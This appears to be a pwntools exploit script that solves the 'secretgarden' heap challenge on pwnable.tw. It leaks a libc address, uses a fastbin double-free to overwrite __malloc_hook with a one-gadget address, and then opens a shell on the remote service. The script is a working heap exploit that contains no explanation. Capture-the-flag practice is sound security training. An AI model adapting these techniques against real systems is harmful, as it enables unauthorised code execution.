#!/usr/bin/python3

from pwn import *

exe = ELF("./secretgarden_patched")
libc = ELF("./libc.so.6")
context.binary = exe

s   = lambda data: p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        c
        ''')
        input()

def add(size, name, color):
    sna(b'choice : ', 1)
    slna(b'name :', size)
    sa(b'name of flower :', name)
    sla(b'color of the flower :', color)

def view():
    sna(b'choice : ', 2)

def dell(index):
    sna(b'choice : ', 3)
    slna(b'garden:', index)

def dell_all():
    sna(b'choice : ', 4)

if args.REMOTE:
    p = remote('chall.pwnable.tw', 10203)
else:
    p = process([exe.path])
GDB()
add(0x100, b'a', b'a')
add(0x60, b'b', b'b')
add(0x60, b'c', b'c')
add(0x60, b'd', b'd')
dell(0)
dell_all()
add(0x100, b'a', b'a')
view()
p.recvuntil(b'Name of the flower[0] :a')
libc_leak = u64(b'\x78' + p.recv(5) + b'\0\0')
log.info(f"libc_leak: {hex(libc_leak)}")
libc.address = libc_leak - 0x3c3b78
log.info(f"libc_base: {hex(libc.address)}")

dell(1)
dell(2)
dell(1)
add(0x60, p64(libc.sym.__malloc_hook - 35), b'a')
add(0x60, b'a', b'a')
add(0x60, b'a', b'a')
add(0x60, p64(0) + b'\0'*3 + p64(libc.address + 0xef6c4) + p64(libc.sym.realloc + 20), p64(0) + b'\0'*3 + p64(libc.address + 0xef6c4) + p64(libc.sym.realloc + 20))
print(hex(libc.sym.realloc))
sna(b'choice : ', 1)
p.interactive()

